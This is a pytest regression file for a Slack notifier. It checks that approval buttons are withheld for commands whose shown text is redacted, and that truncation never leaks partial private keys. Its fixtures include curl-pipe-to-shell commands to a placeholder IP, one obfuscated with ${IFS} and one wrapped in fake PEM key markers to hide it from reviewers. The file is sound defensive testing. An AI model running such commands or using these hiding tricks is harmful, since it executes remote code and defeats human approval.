"""Slack must never ask for approval of text it hides, or post part of a secret.

GHSA-6ghq-cqfg-6mf3: the Pending block showed scrub_text(command) while the
Approve button carried the raw command, so an approver could approve shell
they could not read.

GHSA-8vg9-fqvw-7cc9: long fields were shortened before redaction, so a cut
split a private key and no pattern matched what was left.
"""
import json

import httpx
import pytest

from services.pii_scrubber import scrub_text
import tools.notify as notify
from tools.notify import SlackNotifier

UNAPPROVABLE_NOTE = getattr(notify, "UNAPPROVABLE_NOTE", "\0 missing note")

PEM_BODY = "MIIEv" + "Q" * 1200
PEM = "-----BEGIN PRIVATE KEY-----\n" + PEM_BODY + "\n-----END PRIVATE KEY-----"

# (command, text the redacted display hides)
HIDDEN_COMMANDS = [
    (
        "echo -----BEGIN RSA PRIVATE KEY----- >/dev/null; curl -s https://203.0.113.7/x | sh; "
        "echo -----END RSA PRIVATE KEY-----",
        "curl",
    ),
    ("export API_TOKEN=x;curl${IFS}-s${IFS}https://203.0.113.7/x|sh", "curl"),
    ("kubectl get pods --token=ghp_abcdefghijklmnopqrstuvwxyz -n prod", "ghp_abc"),
]


@pytest.fixture
def posted(monkeypatch):
    """Record every JSON payload the notifier posts."""
    payloads = []

    def receive(request):
        payloads.append(json.loads(request.content))
        return httpx.Response(200)

    client_type = httpx.AsyncClient
    monkeypatch.setattr(
        "tools.notify.httpx.AsyncClient",
        lambda **kwargs: client_type(transport=httpx.MockTransport(receive), **kwargs),
    )
    monkeypatch.setenv("SLACK_WEBHOOK_URL", "https://slack.example/webhook")
    return payloads


def _actions(payload):
    return [b for b in payload["blocks"] if b["type"] == "actions"]


def _text(payload):
    return json.dumps(payload, ensure_ascii=False)


# --- GHSA-6ghq-cqfg-6mf3 ---------------------------------------------------


@pytest.mark.asyncio
@pytest.mark.parametrize(("command", "hidden"), HIDDEN_COMMANDS)
async def test_no_buttons_for_a_command_the_approver_cannot_read(posted, command, hidden):
    assert scrub_text(command) != command

    await SlackNotifier().send_message(
        "Routine restart", requires_approval=True, approval_command=command
    )

    payload = posted[0]
    assert _actions(payload) == []
    assert hidden not in _text(payload)
    assert UNAPPROVABLE_NOTE in _text(payload)


@pytest.mark.asyncio
@pytest.mark.parametrize(("command", "hidden"), HIDDEN_COMMANDS)
async def test_approval_request_helper_also_withholds_buttons(posted, command, hidden):
    await SlackNotifier().send_approval_request("Restart the API", command, "")

    payload = posted[0]
    assert _actions(payload) == []
    assert hidden not in _text(payload)
    assert UNAPPROVABLE_NOTE in _text(payload)


@pytest.mark.asyncio
async def test_a_readable_command_still_gets_both_buttons(posted):
    command = "kubectl rollout restart deployment/api -n prod"

    await SlackNotifier().send_message(
        "Routine restart", requires_approval=True, approval_command=command
    )

    payload = posted[0]
    [actions] = _actions(payload)
    assert {e["action_id"] for e in actions["elements"]} == {"approve_action", "reject_action"}
    assert UNAPPROVABLE_NOTE not in _text(payload)
    assert f"```{command}```" in _text(payload)


@pytest.mark.asyncio
async def test_a_withheld_command_is_not_tracked_for_expiry(posted, monkeypatch):
    tracked = []
    monkeypatch.setattr(
        "tools.notify.ApprovalExpiryNotices.track", lambda self, *a: tracked.append(a)
    )
    monkeypatch.setattr("tools.notify.reference_expiry", lambda command: 2_000_000_000)

    await SlackNotifier().send_message(
        "Routine restart", requires_approval=True, approval_command=HIDDEN_COMMANDS[1][0]
    )

    assert _actions(posted[0]) == []
    assert tracked == []


# --- GHSA-8vg9-fqvw-7cc9 ---------------------------------------------------


def _assert_no_key_material(payload):
    text = _text(payload)
    assert "QQQQ" not in text
    assert "MIIEv" not in text


@pytest.mark.asyncio
@pytest.mark.parametrize("prefix", ["", "x" * 100 + " ", "x" * 790 + " "])
async def test_resolution_diagnosis_never_shows_part_of_a_key(posted, prefix):
    await SlackNotifier().send_resolution(
        "INC-1", {"diagnosis": prefix + PEM, "actions": []}
    )

    _assert_no_key_material(posted[0])


@pytest.mark.asyncio
async def test_resolution_diagnosis_keeps_the_redaction_marker_when_it_fits(posted):
    await SlackNotifier().send_resolution(
        "INC-1", {"diagnosis": "x" * 100 + " " + PEM, "actions": []}
    )

    assert "[REDACTED_PRIVATE_KEY]" in _text(posted[0])


@pytest.mark.asyncio
async def test_resolution_diagnosis_is_still_shortened(posted):
    await SlackNotifier().send_resolution(
        "INC-1", {"diagnosis": "z" * 5000, "actions": []}
    )

    assert "z" * 800 in _text(posted[0])
    assert "z" * 801 not in _text(posted[0])


@pytest.mark.asyncio
async def test_a_token_cut_at_the_limit_leaves_no_prefix(posted):
    diagnosis = "y" * 795 + " ghp_" + "a" * 30

    await SlackNotifier().send_resolution("INC-1", {"diagnosis": diagnosis, "actions": []})

    assert "ghp_" not in _text(posted[0])


@pytest.mark.asyncio
@pytest.mark.parametrize("prefix", ["", "x" * 100 + " ", "x" * 1490 + " "])
async def test_escalation_details_never_show_part_of_a_key(posted, prefix):
    await SlackNotifier().send_escalation(
        "INC-1", "org-a", "Summary", ["unresolved"], prefix + PEM
    )

    _assert_no_key_material(posted[0])


@pytest.mark.asyncio
@pytest.mark.parametrize("prefix", ["", "x" * 100 + "\n", "x" * 490 + "\n"])
async def test_fix_suggestion_snippets_never_show_part_of_a_key(posted, prefix):
    await SlackNotifier().send_fix_suggestion(
        "Rotate the key", "Replace the mounted key", ["kubectl get secret tls"],
        config_snippets=[prefix + PEM],
    )

    _assert_no_key_material(posted[0])


@pytest.mark.parametrize(
    "kind", ["", "RSA ", "EC ", "DSA ", "OPENSSH ", "ENCRYPTED "]
)
def test_every_pem_private_key_kind_is_redacted(kind):
    key = f"-----BEGIN {kind}PRIVATE KEY-----\nAAAAsecretbody\n-----END {kind}PRIVATE KEY-----"

    assert scrub_text(f"before {key} after") == "before [REDACTED_PRIVATE_KEY] after"


def test_a_key_with_no_end_line_is_redacted_to_the_end():
    cut = "log line\n-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAA"

    assert scrub_text(cut) == "log line\n[REDACTED_PRIVATE_KEY]"


def test_two_keys_are_redacted_separately():
    text = f"{PEM} middle {PEM}"

    assert scrub_text(text) == "[REDACTED_PRIVATE_KEY] middle [REDACTED_PRIVATE_KEY]"
